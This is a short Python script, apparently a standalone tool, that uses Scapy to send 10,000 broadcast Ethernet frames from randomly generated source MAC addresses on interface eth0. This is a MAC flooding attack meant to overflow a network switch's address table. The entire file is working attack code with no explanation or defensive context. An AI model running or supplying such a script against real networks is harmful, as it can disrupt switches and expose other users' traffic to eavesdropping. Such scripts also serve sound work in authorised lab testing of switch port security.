#!/usr/bin/env python3

from scapy.all import Ether, sendp
import random, time

iface = "eth0"
count = 10000

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0,255) for _ in range(5))

for i in range(count):
    pkt = Ether(src=random_mac(), dst="ff:ff:ff:ff:ff:ff")/b"MACFLOOD"
    sendp(pkt, iface=iface, verbose=False)
    if i % 500 == 0:
        time.sleep(0.1)